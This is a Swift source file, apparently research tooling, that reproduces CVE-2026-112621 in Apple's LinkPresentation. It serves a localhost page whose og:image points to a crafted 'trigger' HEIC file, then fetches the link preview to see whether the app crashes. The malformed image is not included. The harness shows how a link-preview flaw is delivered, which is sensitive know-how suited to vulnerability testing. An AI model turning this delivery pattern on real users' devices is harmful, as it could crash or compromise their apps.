// LPHeicProbe.swift — CVE-2026-112621 (LinkPresentation animated HEIC mismatch)
//
// Serves a minimal og:image page on 127.0.0.1 and drives LPMetadataProvider,
// matching the Appknox / Xplo8E delivery model. Transcode runs in-process — a
// fault here is an in-app crash (honest boundary), not QuickLook.

import Foundation
import LinkPresentation
import Darwin

enum LPHeicProbe {

    static func documentsDir() -> String {
        FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0].path
    }

    /// Run link-preview fetch against a local mini HTTP server.
    static func run(heicName: String, port: UInt16 = 8765, timeout: TimeInterval = 25) -> [String] {
        var out: [String] = []
        let heicPath = documentsDir() + "/" + heicName
        guard FileManager.default.fileExists(atPath: heicPath) else {
            return ["lpheic: missing \(heicPath) — push trigger_112621.heic first"]
        }
        guard let heicData = try? Data(contentsOf: URL(fileURLWithPath: heicPath)) else {
            return ["lpheic: cannot read \(heicPath)"]
        }
        let html = """
        <!DOCTYPE html><html><head>
        <meta property="og:title" content="lpheic-probe"/>
        <meta property="og:image" content="http://127.0.0.1:\(port)/img.heic"/>
        <meta property="og:image:type" content="image/heic"/>
        </head><body>probe</body></html>
        """
        guard let htmlData = html.data(using: .utf8) else {
            return ["lpheic: html encode failed"]
        }

        let stop = MiniHTTPServer(port: port, html: htmlData, heic: heicData)
        guard stop.start() else {
            return ["lpheic: HTTP listen failed on port \(port)"]
        }
        defer { stop.shutdown() }

        Thread.sleep(forTimeInterval: 0.15)
        out.append("lpheic: server 127.0.0.1:\(port) heic=\(heicData.count)B")

        let pageURL = URL(string: "http://127.0.0.1:\(port)/")!
        let sem = DispatchSemaphore(value: 0)
        var metaErr: Error?
        var meta: LPLinkMetadata?

        let provider = LPMetadataProvider()
        if #available(iOS 15.0, *) {
            provider.shouldFetchSubresources = true
        }

        provider.startFetchingMetadata(for: pageURL) { m, e in
            meta = m
            metaErr = e
            sem.signal()
        }

        let wait = sem.wait(timeout: .now() + timeout)
        if wait == .timedOut {
            out.append("lpheic: timeout after \(Int(timeout))s (no completion handler)")
            return out
        }
        if let e = metaErr {
            out.append("lpheic: LPMetadataProvider error: \(e.localizedDescription)")
        } else {
            out.append("lpheic: metadata ok title=\(meta?.title ?? "nil")")
            out.append("lpheic: iconProvider=\(meta?.iconProvider != nil) imageProvider=\(meta?.imageProvider != nil)")
            out.append("lpheic: videoProvider=\(meta?.videoProvider != nil)")
        }
        out.append("lpheic: process survived — if bug fired without trap, check crash logs")
        return out
    }
}

// MARK: - one-connection HTTP/1.1 (127.0.0.1 only)

private final class MiniHTTPServer {
    let port: UInt16
    let html: Data
    let heic: Data
    private var listenFD: Int32 = -1
    private var queue: DispatchQueue?
    private var running = false

    init(port: UInt16, html: Data, heic: Data) {
        self.port = port
        self.html = html
        self.heic = heic
    }

    func start() -> Bool {
        let fd = socket(AF_INET, SOCK_STREAM, 0)
        guard fd >= 0 else { return false }
        var yes: Int32 = 1
        setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &yes, socklen_t(MemoryLayout.size(ofValue: yes)))
        var addr = sockaddr_in()
        addr.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        addr.sin_family = sa_family_t(AF_INET)
        addr.sin_port = port.bigEndian
        addr.sin_addr.s_addr = inet_addr("127.0.0.1")
        let bindOK = withUnsafePointer(to: &addr) {
            $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                bind(fd, $0, socklen_t(MemoryLayout<sockaddr_in>.size))
            }
        }
        guard bindOK == 0, listen(fd, 8) == 0 else {
            close(fd)
            return false
        }
        listenFD = fd
        running = true
        queue = DispatchQueue(label: "lpheic.http", qos: .userInitiated)
        queue?.async { [weak self] in self?.serveLoop() }
        return true
    }

    func shutdown() {
        running = false
        if listenFD >= 0 { close(listenFD); listenFD = -1 }
    }

    private func serveLoop() {
        while running && listenFD >= 0 {
            var clientAddr = sockaddr_in()
            var len = socklen_t(MemoryLayout<sockaddr_in>.size)
            let client = withUnsafeMutablePointer(to: &clientAddr) {
                $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                    accept(listenFD, $0, &len)
                }
            }
            if client < 0 { continue }
            handle(client: client)
            close(client)
        }
    }

    private func handle(client: Int32) {
        var buf = [UInt8](repeating: 0, count: 4096)
        let n = read(client, &buf, buf.count)
        guard n > 0 else { return }
        let req = String(bytes: buf[0..<n], encoding: .utf8) ?? ""
        let line = req.split(separator: "\n", maxSplits: 1, omittingEmptySubsequences: true).first ?? ""
        let parts = line.split(separator: " ")
        let path = parts.count >= 2 ? String(parts[1]) : "/"
        let body: Data
        let ctype: String
        if path.contains("img.heic") {
            body = heic
            ctype = "image/heic"
        } else {
            body = html
            ctype = "text/html; charset=utf-8"
        }
        let hdr = "HTTP/1.1 200 OK\r\nContent-Type: \(ctype)\r\nContent-Length: \(body.count)\r\nConnection: close\r\n\r\n"
        _ = hdr.withCString { write(client, $0, strlen($0)) }
        body.withUnsafeBytes { raw in
            guard let base = raw.baseAddress else { return }
            _ = write(client, base, body.count)
        }
    }
}
